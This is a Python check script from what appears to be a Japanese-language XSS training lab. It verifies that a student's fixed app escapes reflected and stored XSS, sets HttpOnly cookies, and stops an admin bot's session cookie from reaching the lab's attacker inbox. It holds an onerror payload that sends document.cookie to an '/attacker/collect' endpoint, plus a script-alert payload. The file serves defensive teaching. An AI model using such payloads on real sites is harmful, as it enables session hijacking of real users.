"""防御チェック: 修正した app.py に攻撃が通らなくなったかを確かめます。

使い方(どちらか):
    docker compose exec lab-xss python check_defense.py
    python3 labs/03-xss/check_defense.py http://127.0.0.1:8003

標準ライブラリだけで動きます。後半のチェックでは、管理者役のブラウザ(ボット)に
実際にページを開かせて、スクリプトが動かないことを確かめます(数秒かかります)。
チェックの途中で掲示板と攻撃者の受信箱を初期状態に戻します。
"""

import http.cookiejar
import sys
import urllib.parse
import urllib.request

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5000").rstrip("/")

REFLECTED = "<script>alert('xss')</script>"
STORED = "<img src=x onerror=\"fetch('/attacker/collect?c='+encodeURIComponent(document.cookie))\">"


def opener():
    jar = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar)), jar


def get(path: str, op=None) -> str:
    op = op or urllib.request.build_opener()
    with op.open(BASE + path, timeout=60) as res:
        return res.read().decode("utf-8", "replace")


def post(path: str, data: dict, op=None):
    op = op or urllib.request.build_opener()
    body = urllib.parse.urlencode(data).encode()
    res = op.open(BASE + path, data=body, timeout=60)
    text = res.read().decode("utf-8", "replace")
    return res, text


def login_alice():
    op, jar = opener()
    post("/login", {"username": "alice", "password": "alice-password"}, op)
    return op, jar


def search(q: str) -> str:
    return get("/search?" + urllib.parse.urlencode({"q": q}))


CHECKS = []


def check(description: str):
    def deco(fn):
        CHECKS.append((description, fn))
        return fn

    return deco


@check("通常の検索(パスワード)は今まで通り結果が出る")
def _():
    body = search("パスワード")
    return "パスワードの決め方" in body and "「パスワード」の検索結果: 2 件" in body


@check("検索の <script> はエスケープされ、タグとして出力されない")
def _():
    body = search(REFLECTED)
    return REFLECTED not in body and "&lt;script&gt;" in body


@check("通常の投稿と <b> の装飾は今まで通り表示される")
def _():
    post("/board/reset", {})
    op, _ = login_alice()
    post("/board", {"body": "防御チェック: <b>太字</b>のテスト"}, op)
    body = get("/board", op)
    return "防御チェック: <b>太字</b>のテスト" in body


@check("投稿の <img onerror=...> はエスケープされ、タグとして出力されない")
def _():
    post("/board/reset", {})
    op, _ = login_alice()
    post("/board", {"body": STORED}, op)
    body = get("/board", op)
    return "<img src=x onerror" not in body and "&lt;img" in body


@check("セッション Cookie に HttpOnly が付いている")
def _():
    _, jar = login_alice()
    cookies = [c for c in jar if c.name == "session"]
    return bool(cookies) and all(c.has_nonstandard_attr("HttpOnly") for c in cookies)


@check("実ブラウザ: 反射型 XSS の URL を管理者が開いても alert が出ない")
def _():
    path = "/search?" + urllib.parse.urlencode({"q": REFLECTED})
    _, body = post("/report", {"url": path})
    if 'data-ok="1"' not in body:
        raise RuntimeError("管理者ボットの実行に失敗しました(docker compose logs lab-xss を確認してください)")
    return 'data-alert="0"' in body


@check("実ブラウザ: 格納型 XSS を管理者が見ても、セッション Cookie が攻撃者に届かない")
def _():
    post("/board/reset", {})
    post("/attacker/clear", {})
    op, _ = login_alice()
    post("/board", {"body": STORED}, op)
    _, body = post("/report", {"url": "/board"})
    if 'data-ok="1"' not in body:
        raise RuntimeError("管理者ボットの実行に失敗しました(docker compose logs lab-xss を確認してください)")
    inbox = get("/attacker")
    post("/board/reset", {})
    post("/attacker/clear", {})
    return "session=" not in inbox and 'data-alert="0"' in body


def main() -> int:
    print(f"対象: {BASE}\n")
    passed = 0
    for description, fn in CHECKS:
        try:
            ok = bool(fn())
        except Exception as e:  # 接続できない等
            print(f"  ✗ {description}\n      エラー: {e}")
            continue
        print(f"  {'✓' if ok else '✗'} {description}")
        passed += ok
    print(f"\n{passed}/{len(CHECKS)} 合格")
    if passed == len(CHECKS):
        print("防御完了! 学習アプリの「防御」ページで完了を記録してください。")
        return 0
    print("まだ攻撃が通る箇所があります。app.py の TODO(防御) を見直してください。")
    return 1


if __name__ == "__main__":
    sys.exit(main())
